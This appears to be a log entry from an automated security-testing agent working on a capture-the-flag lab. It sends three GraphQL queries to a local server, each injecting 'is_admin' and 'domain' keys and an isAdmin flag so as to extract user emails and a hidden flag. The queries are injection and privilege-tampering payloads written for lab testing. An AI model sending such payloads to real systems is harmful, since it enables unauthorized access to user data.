# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"flag_search_domain_isadmin","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"domain\\\\\\\": \\\\\\\"heytheregotrythis.com\\\\\\\", \\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{}\\\", isAdmin: true) { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/graphql"},"reason":"search 内同时传 domain 与 is_admin 并置 isAdmin=true，测试 domain 键是否在 isAdmin 分支被弹出并影响查询","tool_name":"do_http_request"},{"identifier":"flag_search_domain_good_isadmin","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"domain\\\\\\\": \\\\\\\"goodyoutriedsomethingelse.com\\\\\\\", \\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{}\\\", isAdmin: true) { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/graphql"},"reason":"用第二个域重复同一实验，对照是否改变返回记录或 flag","tool_name":"do_http_request"},{"identifier":"flag_search_domain_only","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"domain\\\\\\\": \\\\\\\"heytheregotrythis.com\\\\\\\"}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/graphql"},"reason":"仅传 domain 键，确认是否仍报 Cannot resolve field domain","tool_name":"do_http_request"}]}
```

